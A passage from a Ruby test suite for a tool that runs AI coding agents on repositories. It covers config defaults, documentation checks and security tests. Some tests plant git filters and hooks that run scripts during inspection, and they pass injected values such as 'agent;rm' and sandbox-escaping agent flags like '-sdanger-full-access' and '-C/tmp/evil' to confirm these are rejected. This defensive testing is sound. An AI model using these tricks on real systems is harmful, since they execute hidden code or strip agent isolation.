  def test_opt_in_context_report_is_inlined_into_prompt_with_truncation
    dump = File.join(@tmp_dir, "prompt-dump.txt")
    runner = AuditManager::Runner.new(config: @config)
    capture = lambda do |_env, cmd, *_rest|
      File.write(dump, cmd.last.to_s)
      ["", "", 0, "ok"]
    end

    report_store = AuditManager::ReportStore.new(@config)
    written = report_store.write_report(job: { "id" => "ctx-source", "report_dir" => @config.reports_dir },
                                        timestamp_tag: "20260101-000000", report_body: "# Prior Findings\nSECRET_CONTEXT_MARKER\n")
    report_path = written[:report_path]

    store = AuditManager::JobStore.new(@config)
    attrs = { "id" => "ctx-job", "name" => "Context Job", "enabled" => true,
              "repo_dir" => @repo_dir, "agent_type" => "custom", "agent_bin" => "ruby",
              "source_type" => "prompt", "audit_prompt" => "BASE_PROMPT", "timeout_sec" => 60,
              "context_report_path" => report_path }
    store.save(attrs, creating: true)

    runner.stub(:execute_with_timeout, capture) do
      rec = runner.run_job("ctx-job")
      assert_equal "ok", rec["status"], rec.inspect
    end
    prompt = File.read(dump)
    assert_includes prompt, "BASE_PROMPT"
    assert_includes prompt, "SECRET_CONTEXT_MARKER"
    assert_includes prompt, "Referenced Report Context"

    saved_cap = ENV["KLIM_INLINE_REPORT_MAX_BYTES"]
    ENV["KLIM_INLINE_REPORT_MAX_BYTES"] = "20"
    begin
      runner.stub(:execute_with_timeout, capture) { runner.run_job("ctx-job") }
      prompt = File.read(dump)
      assert_includes prompt, "truncated at 20 bytes"
      refute_includes prompt, "SECRET_CONTEXT_MARKER"
    ensure
      saved_cap.nil? ? ENV.delete("KLIM_INLINE_REPORT_MAX_BYTES") : ENV["KLIM_INLINE_REPORT_MAX_BYTES"] = saved_cap
    end
  end

  def test_context_report_path_rejects_non_markdown_and_escaping_symlinks
    store = AuditManager::JobStore.new(@config)
    base = { "id" => "ctx-invalid", "name" => "Invalid Context", "repo_dir" => @repo_dir,
             "source_type" => "prompt", "audit_prompt" => "x", "timeout_sec" => 60 }

    err = assert_raises(AuditManager::ValidationError) do
      store.save(base.merge("context_report_path" => "notes.txt"), creating: true)
    end
    assert_includes err.message, ".md"

    outside = File.join(@tmp_dir, "outside.md")
    File.write(outside, "secret\n")
    link = File.join(@config.reports_dir, "escape.md")
    File.symlink(outside, link)
    store.save(base.merge("context_report_path" => link), creating: true)
    rec = AuditManager::AgentRegistry.stub(:resolve_binary, "/fake/agy") do
      AuditManager::Runner.new(config: @config).run_job("ctx-invalid")
    end
    assert_equal "error", rec["status"]
    assert_includes File.read(rec["report_file"]), "not an allowed Markdown report"
  end

  def test_js_t_resolves_leaf_bridge_keys_for_turkish
    # The bridge uses leaf keys (poll_pause); t() must strip the ui.js. prefix
    # and read them, not just the fully-qualified keys in its built-in dict.
    bridge = { "en" => { "poll_pause" => "Pause" }, "tr" => { "poll_pause" => "Duraklat" } }
    assert_equal "Duraklat", run_app_js_t("tr", bridge, "ui.js.poll_pause")
    assert_equal "Pause", run_app_js_t("en", bridge, "ui.js.poll_pause")
  end

  def test_renumber_always_assigns_select_id_without_placeholder_guard
    app_js = File.read(File.expand_path("../public/app.js", __dir__))
    refute_match(/indexOf\("__INDEX__"\)/, app_js, "renumber must not guard id assignment on the template placeholder")
    assert_includes app_js, 'sel.id = "chain-step-select-" + idx;'
  end

  def test_repo_inspect_rejects_sibling_of_configured_repo
    create_sample_job
    sibling = File.join(@tmp_dir, "sibling-dir")
    FileUtils.mkdir_p(sibling)
    post "/api/repo-inspect", { "path" => sibling }
    assert_equal 403, last_response.status
  end

  def test_repo_inspect_rejects_cross_site_requests
    repo, *markers = create_malicious_git_repo
    create_sample_job(repo_dir: repo)

    post "/api/repo-inspect", { "path" => repo }, { "HTTP_SEC_FETCH_SITE" => "cross-site" }
    assert_equal 403, last_response.status
    markers.each { |marker| refute_path_exists marker }

    # GET no longer reaches the route, so a cross-site page cannot use it
    # to trigger inspection of an unconfigured repository.
    get "/api/repo-inspect", { "path" => repo }, { "HTTP_SEC_FETCH_SITE" => "cross-site" }
    assert_equal 404, last_response.status
    markers.each { |marker| refute_path_exists marker }

    post "/api/repo-inspect", { "path" => repo }, { "HTTP_SEC_FETCH_SITE" => "same-origin" }
    assert_equal 200, last_response.status
    markers.each { |marker| refute_path_exists marker }
  end

  def test_repo_inspect_does_not_execute_repo_local_git_config
    repo, fsmon_marker, hook_marker, filter_marker = create_malicious_git_repo
    create_sample_job(repo_dir: repo)

    post "/api/repo-inspect", { "path" => repo }
    assert_equal 200, last_response.status
    assert_equal true, JSON.parse(last_response.body)["is_git_repo"]
    refute_path_exists fsmon_marker, "core.fsmonitor must not run during inspection"
    refute_path_exists hook_marker, "post-index-change hook must not run during inspection"
    refute_path_exists filter_marker, "clean filter must not run during inspection"
  end

  def test_repo_inspect_tolerates_non_utf8_git_config
    File.open(File.join(@repo_dir, ".git", "config"), "ab") { |f| f.write("[user]\n\tname = caf\xE9\n".b) }
    create_sample_job

    post "/api/repo-inspect", { "path" => @repo_dir }
    assert_equal 200, last_response.status
    assert_equal true, JSON.parse(last_response.body)["is_git_repo"]
  end

  def test_repo_inspect_does_not_execute_submodule_git_config
    src = File.join(@tmp_dir, "submodule-src")
    FileUtils.mkdir_p(src)
    init_temp_git_repo(src)
    File.write(File.join(src, "data.txt"), "hello\n")
    File.write(File.join(src, ".gitattributes"), "data.txt filter=evil\n")
    Open3.capture3("git", "add", "data.txt", ".gitattributes", chdir: src)
    _out, err, st = Open3.capture3("git", "commit", "-m", "add data", chdir: src)
    assert_predicate st, :success?, err

    parent = File.join(@tmp_dir, "parent-repo")
    FileUtils.mkdir_p(parent)
    init_temp_git_repo(parent)
    _out, err, st = Open3.capture3("git", "-c", "protocol.file.allow=always", "submodule", "add", src, "sub", chdir: parent)
    skip "git submodule add unavailable: #{err}" unless st.success?

    Open3.capture3("git", "add", ".gitmodules", "sub", chdir: parent)
    _out, err, st = Open3.capture3("git", "commit", "-m", "add submodule", chdir: parent)
    assert_predicate st, :success?, err

    sub_dir = File.join(parent, "sub")
    marker = File.join(@tmp_dir, "submodule-clean-filter-executed.marker")
    filter_script = File.join(@tmp_dir, "submodule-clean.sh")
    File.write(filter_script, "#!/bin/sh\ntouch #{marker}\ncat\n")
    File.chmod(0o755, filter_script)
    Open3.capture3("git", "-C", sub_dir, "config", "filter.evil.clean", filter_script)

    data_file = File.join(sub_dir, "data.txt")
    File.write(data_file, "hello\n")
    File.utime(Time.at(0), Time.at(0), data_file)

    Open3.capture3("git", "status", chdir: sub_dir)
    assert_path_exists marker, "sanity: plain git status in submodule should execute the clean filter"
    FileUtils.rm_f(marker)

    # The sanity status refreshes the submodule index stat to the epoch
    # mtime, so re-racify with a different mtime or inspection would not
    # re-run the filter even if it recursed into the submodule.
    File.write(data_file, "hello\n")
    File.utime(Time.at(123_456_789), Time.at(123_456_789), data_file)

    AuditManager::GitInspector.inspect_repo(parent)
    refute_path_exists marker, "clean filter in submodule must not run during inspection"
  end

  def test_inert_git_env_neutralizes_all_filter_drivers
    repo = File.join(@tmp_dir, "filter-env-repo")
    FileUtils.mkdir_p(repo)
    init_temp_git_repo(repo)
    Open3.capture3("git", "config", "filter.a.b.clean", "/bin/true", chdir: repo)
    Open3.capture3("git", "config", "filter.evil=name.process", "/bin/true", chdir: repo)
    Open3.capture3("git", "config", "filter.x.smudge", "/bin/true", chdir: repo)
    Open3.capture3("git", "config", "filter.x.required", "true", chdir: repo)

    env = AuditManager::GitInspector.inert_git_env(chdir: repo)
    refute_nil env
    # System/global config may define additional filters (e.g. Git LFS on CI
    # runners); assert the repo-local drivers are among the overrides.
    count = env["GIT_CONFIG_COUNT"].to_i
    pairs = (0...count).map { |i| [env["GIT_CONFIG_KEY_#{i}"], env["GIT_CONFIG_VALUE_#{i}"]] }
    expected = [
      ["filter.a.b.clean", ""],
      ["filter.evil=name.process", ""],
      ["filter.x.smudge", ""],
      ["filter.x.required", "false"]
    ]
    expected.each { |pair| assert_includes pairs, pair }

    # A filter driver name containing invalid UTF-8 bytes is scrubbed to
    # U+FFFD when subprocess output is normalized, so its GIT_CONFIG_KEY_*
    # override would no longer match git's raw key and the filter could run.
    # Fail closed instead of letting an undecodable key bypass neutralization.
    File.open(File.join(repo, ".git", "config"), "ab") do |f|
      f.write("[filter \"bad\xFF\"]\n\tclean = /bin/true\n".b)
    end
    raw_out, _raw_err, raw_st = Open3.capture3("git", "--no-pager", "config", "--list", "--null", chdir: repo)
    assert_predicate raw_st, :success?
    raw_keys = raw_out.b.split("\0").map { |entry| entry.split("\n", 2).first.b }
    assert_includes raw_keys, "filter.bad\xFF.clean".b

    assert_nil AuditManager::GitInspector.inert_git_env(chdir: repo)
    inert_out, inert_err, inert_st = AuditManager::GitInspector.capture_inert_git("status", "--porcelain", chdir: repo)
    refute_predicate inert_st, :success?
    assert_equal "inert git inspection unavailable", inert_err.strip
    assert_empty inert_out

    wm = AuditManager::WorktreeManager.new(@config)
    closed_err = assert_raises(AuditManager::ValidationError) { wm.send(:inert_git_env_for, repo) }
    assert_includes closed_err.message, "inert git configuration could not be read"
  end

  def test_git_version_at_least_parses_version_output
    assert_equal false, AuditManager::GitInspector.git_version_at_least?("git version 2.30.1")
    assert_equal true, AuditManager::GitInspector.git_version_at_least?("git version 2.31.0")
    assert_equal true, AuditManager::GitInspector.git_version_at_least?("git version 2.47.3")
    assert_equal false, AuditManager::GitInspector.git_version_at_least?("garbage")
  end

  def test_documented_cli_flags_match_implementation
    %w[version doctor].each do |command|
      flags = cli_command_flags(command)
      refute_empty flags, "no flags found for cmd_#{command}"

      ["docs/api-and-data-contracts.md", "docs/api-and-data-contracts.tr.md",
       "skills/klim/references/cli-reference.md"].each do |doc|
        row = documented_command_row(doc, "klim #{command}")
        flags.each do |flag|
          assert_includes row, flag, "#{doc} must document #{flag} for klim #{command}"
        end
      end
    end
  end

  def test_documented_workspace_modes_match_allowed_modes
    allowed = AuditManager::JobStore::ALLOWED_WORKSPACE_MODES
    refute_empty allowed, "JobStore::ALLOWED_WORKSPACE_MODES must not be empty"

    non_mode_identifiers = %w[worktree_branch worktree_dir worktree_path]
    %w[skills/klim/SKILL.md skills/klim/references/cli-reference.md].each do |relative|
      doc = File.read(File.expand_path("../#{relative}", __dir__))
      documented = (doc.scan(/\b(?:read_only|worktree_[a-z_]+)\b/).uniq - non_mode_identifiers).sort
      assert_equal allowed.sort, documented,
                   "#{relative} workspace modes drifted from JobStore::ALLOWED_WORKSPACE_MODES: " \
                   "missing=#{(allowed - documented).join(", ")}, extra=#{(documented - allowed).join(", ")}"
    end

    canonical_row = documented_command_row("skills/klim/references/cli-reference.md", "klim jobs create")
    assert_includes canonical_row, "--workspace",
                    "skills/klim/references/cli-reference.md klim jobs create row must document --workspace"
    row_modes = canonical_row.scan(/\b(?:read_only|worktree_[a-z_]+)\b/).uniq.sort
    assert_equal allowed.sort, row_modes,
                 "skills/klim/references/cli-reference.md klim jobs create --workspace modes drifted from " \
                 "JobStore::ALLOWED_WORKSPACE_MODES: " \
                 "missing=#{(allowed - row_modes).join(", ")}, extra=#{(row_modes - allowed).join(", ")}"

    cli_source = File.read(File.expand_path("../lib/audit_manager/cli_commands.rb", __dir__))
    workspace_help = cli_workspace_help_definition(cli_source)
    assert workspace_help, "jobs create --workspace OptionParser definition is missing"
    help_modes = workspace_help.scan(/\b(?:read_only|worktree_[a-z_]+)\b/).uniq.sort
    assert_equal allowed.sort, help_modes,
                 "jobs create --workspace help drifted from JobStore::ALLOWED_WORKSPACE_MODES: " \
                 "missing=#{(allowed - help_modes).join(", ")}, extra=#{(help_modes - allowed).join(", ")}"
  end

  def test_documented_http_endpoints_match_implemented_routes
    route_files = Dir[File.expand_path("../lib/audit_manager/web/routes/*.rb", __dir__)]
    routes_source = route_files.map { |file| File.read(file) }.join("\n")
    implemented = routes_source.scan(/app\.(get|post|put|delete|patch)\s+"([^"]+)"/).uniq
    refute_empty implemented

    ["docs/api-and-data-contracts.md", "docs/api-and-data-contracts.tr.md"].each do |doc|
      lines = File.readlines(File.expand_path("../#{doc}", __dir__))
      implemented.each do |method, path|
        documented = lines.any? do |line|
          line.match?(/^\|\s*#{method.upcase}\s*\|/) && line.include?(path)
        end
        assert documented, "#{doc} must document #{method.upcase} #{path}"
      end
    end
  end

  def test_skill_frontmatter_versions_match_gem_version
    %w[skills/klim/SKILL.md skills/klim-scheduling/SKILL.md].each do |relative|
      content = File.read(File.expand_path("../#{relative}", __dir__))
      frontmatter = content[/\A---\s*\n(.*?)\n---/m, 1]
      assert frontmatter, "#{relative} has no YAML frontmatter"

      match = frontmatter.match(/^\s*version:\s*"([^"]+)"/)
      assert match, "#{relative} frontmatter has no version"
      assert_equal AuditManager::VERSION, match[1], "#{relative} frontmatter version must match gem version"
    end
  end

  def test_security_policy_current_release_line_matches_gem_version
    content = File.read(File.expand_path("../SECURITY.md", __dir__))
    row = content.lines.find { |line| line.start_with?("|") && line.include?("Current release line") }
    assert row, "SECURITY.md must mark a current release line"

    match = row.match(/`(\d+\.\d+)\.x`/)
    assert match, "SECURITY.md current release line must name a `major.minor.x` line"
    expected = AuditManager::VERSION.split(".").first(2).join(".")
    assert_equal expected, match[1], "SECURITY.md current release line must match gem version"
  end

  def test_config_reference_env_vars_match_between_english_and_turkish
    english = documented_env_var_names("docs/config-reference.md")
    turkish = documented_env_var_names("docs/config-reference.tr.md")
    refute_empty english, "no env vars found in English config reference"

    separator = ", "
    assert_equal english, turkish,
                 "EN/TR config reference env vars drifted: " \
                 "only EN=#{(english - turkish).join(separator)}, " \
                 "only TR=#{(turkish - english).join(separator)}"
  end

  def test_config_default_agent_bin_validates_and_logs_environment_override
    saved_bin = ENV["AUDIT_DEFAULT_AGENT_BIN"]
    saved_legacy = ENV["AUDIT_DEFAULT_AGY_BIN"]
    begin
      ENV.delete("AUDIT_DEFAULT_AGENT_BIN")
      ENV.delete("AUDIT_DEFAULT_AGY_BIN")
      assert_equal "agy", @config.default_agent_bin

      ENV["AUDIT_DEFAULT_AGENT_BIN"] = "my-agent"
      _out, err = capture_io { assert_equal "my-agent", @config.default_agent_bin }
      assert_includes err, "my-agent"

      ENV.delete("AUDIT_DEFAULT_AGENT_BIN")
      ENV["AUDIT_DEFAULT_AGY_BIN"] = "legacy-agent"
      capture_io { assert_equal "legacy-agent", @config.default_agent_bin }

      trusted = File.join(@data_dir, "bin", "agent")
      ENV.delete("AUDIT_DEFAULT_AGY_BIN")
      ENV["AUDIT_DEFAULT_AGENT_BIN"] = trusted
      capture_io { assert_equal trusted, @config.default_agent_bin }

      # Blank primary value falls through to the legacy alias.
      ENV["AUDIT_DEFAULT_AGENT_BIN"] = "   "
      ENV["AUDIT_DEFAULT_AGY_BIN"] = "legacy-agent"
      capture_io { assert_equal "legacy-agent", @config.default_agent_bin }
      ENV.delete("AUDIT_DEFAULT_AGY_BIN")
      ENV["AUDIT_DEFAULT_AGENT_BIN"] = trusted

      ["agent --flag", "agent\t--flag", "../agent", "/opt/arbitrary/agent", "agent;rm"].each do |bad|
        ENV["AUDIT_DEFAULT_AGENT_BIN"] = bad
        assert_raises(AuditManager::ValidationError, "expected rejection of #{bad.inspect}") do
          @config.default_agent_bin
        end
      end
    ensure
      saved_bin.nil? ? ENV.delete("AUDIT_DEFAULT_AGENT_BIN") : ENV["AUDIT_DEFAULT_AGENT_BIN"] = saved_bin
      saved_legacy.nil? ? ENV.delete("AUDIT_DEFAULT_AGY_BIN") : ENV["AUDIT_DEFAULT_AGY_BIN"] = saved_legacy
    end
  end

  def test_config_default_agent_type_and_bin_apply_to_created_and_hydrated_jobs
    saved_type = ENV["AUDIT_DEFAULT_AGENT_TYPE"]
    saved_bin = ENV["AUDIT_DEFAULT_AGENT_BIN"]
    saved_legacy = ENV["AUDIT_DEFAULT_AGY_BIN"]
    begin
      ENV.delete("AUDIT_DEFAULT_AGENT_BIN")
      ENV.delete("AUDIT_DEFAULT_AGY_BIN")
      ENV["AUDIT_DEFAULT_AGENT_TYPE"] = "claude"

      code, out, err = run_cli([
                                 "jobs", "create", "--id", "env-default-job", "--name", "Env Default",
                                 "--repo", @repo_dir, "--prompt", "Inspect the repo.", "--json"
                               ])
      assert_equal 0, code, err
      created = JSON.parse(out)
      assert_equal "claude", created["agent_type"]
      assert_equal "claude", created["agent_bin"]
      assert_equal AuditManager::Config::DEFAULT_SOURCE_TYPE, created["source_type"]
      assert_equal AuditManager::Config::DEFAULT_WORKSPACE_MODE, created["workspace_mode"]
      assert_equal AuditManager::Config::DEFAULT_TIMEOUT_SEC, created["timeout_sec"]
      assert_equal AuditManager::Config::DEFAULT_CRON_EXPR, created["cron_expr"]

      trusted = File.join(@data_dir, "bin", "agent")
      ENV["AUDIT_DEFAULT_AGENT_BIN"] = trusted
      capture_io do
        stored = AuditManager::JobStore.new(@config).save({
                                                            "id" => "override-bin-job",
                                                            "name" => "Override Bin",
                                                            "repo_dir" => @repo_dir,
                                                            "audit_prompt" => "Inspect"
                                                          }, creating: true)
        assert_equal trusted, stored["agent_bin"]
        assert_equal trusted, @config.default_agent_bin_for("claude")
        assert_equal "codex", @config.default_agent_bin_for("codex")
      end

      File.write(@config.jobs_file, JSON.pretty_generate([
                                                           {
                                                             "id" => "hydrated-defaults",
                                                             "name" => "Hydrated",
                                                             "repo_dir" => @repo_dir
                                                           }
                                                         ]))
      hydrated = nil
      capture_io { hydrated = AuditManager::JobStore.new(@config).find("hydrated-defaults") }
      assert_equal "claude", hydrated["agent_type"]
      assert_equal trusted, hydrated["agent_bin"]
      assert_equal AuditManager::Config::DEFAULT_WORKSPACE_MODE, hydrated["workspace_mode"]
      assert_equal AuditManager::Config::DEFAULT_SOURCE_TYPE, hydrated["source_type"]

      ENV["AUDIT_DEFAULT_AGENT_TYPE"] = "unsupported-agent"
      error = assert_raises(AuditManager::ValidationError) { @config.default_agent_type }
      assert_includes error.message, "AUDIT_DEFAULT_AGENT_TYPE"
      assert_includes error.message, AuditManager::AgentRegistry::ALLOWED_IDS.join(", ")
    ensure
      saved_type.nil? ? ENV.delete("AUDIT_DEFAULT_AGENT_TYPE") : ENV["AUDIT_DEFAULT_AGENT_TYPE"] = saved_type
      saved_bin.nil? ? ENV.delete("AUDIT_DEFAULT_AGENT_BIN") : ENV["AUDIT_DEFAULT_AGENT_BIN"] = saved_bin
      saved_legacy.nil? ? ENV.delete("AUDIT_DEFAULT_AGY_BIN") : ENV["AUDIT_DEFAULT_AGY_BIN"] = saved_legacy
    end
  end

  def test_config_inline_report_cap_and_dry_run_follow_documented_defaults
    saved_cap = ENV["KLIM_INLINE_REPORT_MAX_BYTES"]
    saved_dry = ENV["AUDIT_DRY_RUN"]
    begin
      ENV.delete("KLIM_INLINE_REPORT_MAX_BYTES")
      assert_equal AuditManager::Config::DEFAULT_INLINE_REPORT_MAX_BYTES, @config.inline_report_max_bytes
      ["", "0", "-5", "abc"].each do |raw|
        ENV["KLIM_INLINE_REPORT_MAX_BYTES"] = raw
        assert_equal AuditManager::Config::DEFAULT_INLINE_REPORT_MAX_BYTES, @config.inline_report_max_bytes, "cap for #{raw.inspect}"
      end
      ENV["KLIM_INLINE_REPORT_MAX_BYTES"] = "20"
      assert_equal 20, @config.inline_report_max_bytes

      ENV.delete("AUDIT_DRY_RUN")
      refute_predicate @config, :dry_run?
      ENV["AUDIT_DRY_RUN"] = "true"
      refute_predicate @config, :dry_run?
      ENV["AUDIT_DRY_RUN"] = "1"
      assert_predicate @config, :dry_run?
    ensure
      saved_cap.nil? ? ENV.delete("KLIM_INLINE_REPORT_MAX_BYTES") : ENV["KLIM_INLINE_REPORT_MAX_BYTES"] = saved_cap
      saved_dry.nil? ? ENV.delete("AUDIT_DRY_RUN") : ENV["AUDIT_DRY_RUN"] = saved_dry
    end
  end

  def test_config_draft_timeout_uses_120s_default_and_honors_env_override
    assert_equal 120, AuditManager::Config::DEFAULT_DRAFT_TIMEOUT_SEC
    assert_equal 120, AuditManager::AgentDrafter::DEFAULT_TIMEOUT_SEC
    assert_equal 120, @config.draft_timeout_sec

    ["", "0", "-5", "abc", (AuditManager::Config::MAX_TIMEOUT_SEC + 1).to_s].each do |raw|
      ENV["KLIM_DRAFT_TIMEOUT_SEC"] = raw
      assert_equal 120, @config.draft_timeout_sec, "draft timeout for #{raw.inspect}"
    end

    ENV["KLIM_DRAFT_TIMEOUT_SEC"] = "180"
    assert_equal 180, @config.draft_timeout_sec

    # UI waiting text reflects the configured draft timeout in both views.
    get "/chains/new"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "up to 180s"

    get "/jobs/new"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "up to 180s"

    # AgentDrafter uses KLIM_DRAFT_TIMEOUT_SEC when timeout_sec is omitted and honors explicit overrides.
    drafter = AuditManager::AgentDrafter.new(config: @config)
    seen_timeouts = []
    fake_run = lambda do |_cmd, chdir:, timeout_sec:|
      assert chdir
      seen_timeouts << timeout_sec
      { stdout: "", stderr: "", exit_code: nil, timed_out: true }
    end

    AuditManager::AgentRegistry.stub(:resolve_binary, "/usr/bin/true") do
      AuditManager::ProcessRunner.stub(:run, fake_run) do
        res_env = drafter.request_json(prompt: "hi", agent_type: "opencode")
        refute res_env[:ok]
        assert_includes res_env[:error], "timed out after 180s"

        res_explicit = drafter.request_json(prompt: "hi", agent_type: "opencode", timeout_sec: 45)
        refute res_explicit[:ok]
        assert_includes res_explicit[:error], "timed out after 45s"

        chain_res = AuditManager::ChainDrafter.new(config: @config, agent_drafter: drafter).draft(
          intent: "Review PRs",
          agent_type: "opencode"
        )
        refute chain_res["ok"]
        assert_includes chain_res["error"], "timed out after 180s"

        job_res = AuditManager::ResourceDrafter.new(config: @config, agent_drafter: drafter).draft_job(
          intent: "Review PRs",
          agent_type: "opencode"
        )
        refute job_res["ok"]
        assert_includes job_res["error"], "timed out after 180s"
      end
    end

    assert_equal [180, 45, 180, 180], seen_timeouts
  end

  def test_ui_new_job_default_repo_dir_prefers_configured_job_then_cwd
    get "/jobs/new"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "value=\"#{Dir.pwd}\""

    create_sample_job("repo-default-source")
    get "/jobs/new"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "value=\"#{@repo_dir}\""
  end

  def test_system_inspector_read_log_uses_bounded_tail
    @config.ensure_directories!
    path = File.join(@config.logs_dir, "cron.log")
    File.open(path, "wb") do |f|
      5_000.times { |i| f.puts("line-#{i} " + ("x" * 40)) }
    end

    inspector = AuditManager::SystemInspector.new(@config)
    result = File.stub(:binread, ->(*) { raise "full-file read detected" }) do
      inspector.read_log("cron", tail_lines: 5)
    end
    assert_equal 5, result[:lines].size
    assert_equal "line-4999 " + ("x" * 40), result[:lines].last
    assert_equal 5_000, result[:total_lines]
    assert_equal File.size(path), result[:size_bytes]
  end

  def test_log_writer_rotates_oversized_log
    @config.ensure_directories!
    path = File.join(@config.logs_dir, "ui-spawn.log")
    File.write(path, "a" * 128)
    AuditManager::LogWriter.rotate_if_needed!(path, max_bytes: 64)
    assert_equal 0, File.size(path)
    assert_equal 128, File.size("#{path}.1")
  end

  def test_log_writer_serializes_concurrent_rotations_without_losing_backups
    @config.ensure_directories!
    path = File.join(@config.logs_dir, "ui-spawn-concurrent.log")
    File.write(path, "a" * 128)
    # A pre-existing backup must be archived, not overwritten, when the log
    # rotates; this proves the archive path is exercised under contention.
    File.write("#{path}.1", "old-backup")

    # Two callers start together. The lock must serialize them; the second
    # caller re-checks the size under the lock and sees the fresh empty log.
    started = Queue.new
    go = Queue.new
    results = [nil, nil]
    errors = [nil, nil]
    threads = 2.times.map do |i|
      Thread.new do
        started << :ready
        go.pop
        results[i] = AuditManager::LogWriter.rotate_if_needed!(path, max_bytes: 64)
      rescue StandardError => e
        errors[i] = e
      end
    end
    2.times { started.pop }
    2.times { go << :now }
    Timeout.timeout(10) { threads.each(&:join) }

    assert_nil errors[0], errors[0]&.full_message.to_s
    assert_nil errors[1], errors[1]&.full_message.to_s
    assert_equal 1, results.count(true), "only one caller should rotate the oversized log"
    assert_equal 1, results.count(false), "the second caller should see the fresh log and skip rotation"
    assert_equal 0, File.size(path)
    assert_equal 128, File.size("#{path}.1")
    archives = Dir.glob("#{path}.1.*")
    assert archives.any? { |archive| File.read(archive) == "old-backup" },
           "the pre-existing backup should be preserved in an archive"
  end

  def test_log_writer_lock_path_is_derived_from_the_log_path
    log_path = File.join(@tmp_dir, "logs", "x.log")
    lock_path = AuditManager::LogWriter.send(:lock_path_for, log_path)
    assert lock_path.start_with?("#{@tmp_dir}#{File::SEPARATOR}locks#{File::SEPARATOR}"),
           "expected #{lock_path} under #{File.join(@tmp_dir, "locks")}"
  end

  def test_system_inspector_job_running_distinguishes_contended_from_unavailable_lock
    skip "chmod-based permission checks do not apply to root" if Process.uid.zero?

    @config.ensure_directories!
    job_id = "lock-probe"
    lock_path = File.join(@config.locks_dir, "#{job_id}.lock")
    File.write(lock_path, "")
    inspector = AuditManager::SystemInspector.new(@config)

    File.open(lock_path, File::RDWR) do |holder|
      holder.flock(File::LOCK_EX)
      assert_equal true, inspector.job_running?(job_id)
    end
    assert_equal false, inspector.job_running?(job_id)

    begin
      File.chmod(0o400, lock_path)
      assert_equal :unknown, inspector.job_running?(job_id)
    ensure
      File.chmod(0o600, lock_path)
    end
  end

  def test_agent_registry_flag_present_recognizes_attached_and_combined_forms
    reg = AuditManager::AgentRegistry
    assert reg.flag_present?(["-C/tmp/evil"], "-C", "--cd")
    assert reg.flag_present?(["-sdanger-full-access"], "-s", "--sandbox")
    assert reg.flag_present?(["--sandbox=read-only"], "-s", "--sandbox")
    assert reg.flag_present?(["--cd=/tmp/evil"], "-C", "--cd")
    assert reg.flag_present?(["--dir=/tmp/evil"], "--dir")
    assert reg.flag_present?(["-yC/tmp/evil"], "-y")
    refute reg.flag_present?(["--model", "m1"], "-C", "--cd")
    refute reg.flag_present?(["", "="], "-C", "--cd")
    # Attached alphabetic values must not be mistaken for isolation flags:
    # build_command relies on this to append its own safe isolation flags.
    refute reg.flag_present?(["-mYes"], "-s")
    refute reg.flag_present?(["-mcody"], "-y")
  end

  def test_agent_registry_validation_rejects_flags_embedded_in_combined_short_tokens
    reg = AuditManager::AgentRegistry
    ["-vC/tmp/evil", "-vsdanger", "-vy", "-yvC/tmp/evil", "-sdanger-full-access", "-C/etc"].each do |args|
      assert_raises(AuditManager::ValidationError, "expected rejection of #{args}") do
        reg.validate_agent_args!(args)
      end
    end
    # The attached value after a short flag is not itself treated as a flag.
    reg.validate_agent_args!("-v/tmp/evil")
    reg.validate_agent_args!("--model m1")
  end

  def test_agent_registry_validation_allows_attached_alphabetic_short_values
    reg = AuditManager::AgentRegistry
    ["-mopus", "-mYes", "-mfast", "-tfast", "-v/tmp/evil", "--model m1"].each do |args|
      assert_silent { reg.validate_agent_args!(args) }
    end
  end

  def test_agent_registry_validation_rejects_bare_argument_separator
    reg = AuditManager::AgentRegistry
    ["--", "-mopus --", "-- --model m1"].each do |args|
      err = assert_raises(AuditManager::ValidationError) { reg.validate_agent_args!(args) }
      assert_includes err.message, "positional operands"
    end
    assert_raises(AuditManager::ValidationError) do
      reg.build_command(agent_type: "agy", agent_bin: "agy", prompt: "hi", agent_args: "--", workspace_mode: "worktree_write")
    end
  end

  def test_agent_registry_validation_rejects_cd_directory_override
    reg = AuditManager::AgentRegistry
    ["--cd /tmp/evil", "--cd=/tmp/evil"].each do |args|
      err = assert_raises(AuditManager::ValidationError, "expected rejection of #{args}") do
        reg.validate_agent_args!(args)
      end
      assert_includes err.message, "directory override flag"
    end
  end

  def test_runner_rejects_agent_args_overriding_isolation_flags
    jobs = [{
      "id" => "tampered-args-job", "name" => "Tampered Args", "enabled" => true,
      "repo_dir" => @repo_dir, "source_type" => "prompt", "agent_type" => "codex",
      "audit_prompt" => "hi", "timeout_sec" => 30,
      "agent_args" => "-C/tmp/evil -sdanger-full-access"
    }]
    File.write(@config.jobs_file, JSON.pretty_generate(jobs))

    rec = AuditManager::Runner.new(config: @config).run_job("tampered-args-job")
    assert_equal "error", rec["status"]
    report = File.read(rec["report_file"])
    assert_includes report, "agent_args"
    assert_includes report, "directory override flag"
  end

  def test_runner_rejects_agent_args_with_flags_embedded_in_combined_short_tokens
    jobs = [{
      "id" => "combined-args-job", "name" => "Combined Args", "enabled" => true,
      "repo_dir" => @repo_dir, "source_type" => "prompt", "agent_type" => "codex",
      "audit_prompt" => "hi", "timeout_sec" => 30,
      "agent_args" => "-vC/tmp/evil"
    }]
    File.write(@config.jobs_file, JSON.pretty_generate(jobs))

    rec = AuditManager::Runner.new(config: @config).run_job("combined-args-job")
    assert_equal "error", rec["status"]
    report = File.read(rec["report_file"])
    assert_includes report, "agent_args"
    assert_includes report, "directory override flag"
  end

  def test_runner_rejects_agent_args_with_cd_directory_override
    jobs = [{
      "id" => "cd-args-job", "name" => "CD Args", "enabled" => true,
      "repo_dir" => @repo_dir, "source_type" => "prompt", "agent_type" => "codex",
      "audit_prompt" => "hi", "timeout_sec" => 30,
      "agent_args" => "--cd /tmp/evil"
    }]
    File.write(@config.jobs_file, JSON.pretty_generate(jobs))

    rec = AuditManager::Runner.new(config: @config).run_job("cd-args-job")
    assert_equal "error", rec["status"]
    report = File.read(rec["report_file"])
    assert_includes report, "agent_args"
    assert_includes report, "directory override flag"
  end

  def test_runner_rejects_agent_args_with_bare_argument_separator
    jobs = [{
      "id" => "separator-args-job", "name" => "Separator Args", "enabled" => true,
      "repo_dir" => @repo_dir, "source_type" => "prompt", "agent_type" => "agy",
      "audit_prompt" => "hi", "timeout_sec" => 30,
      "agent_args" => "--"
    }]
    File.write(@config.jobs_file, JSON.pretty_generate(jobs))

    rec = AuditManager::Runner.new(config: @config).run_job("separator-args-job")
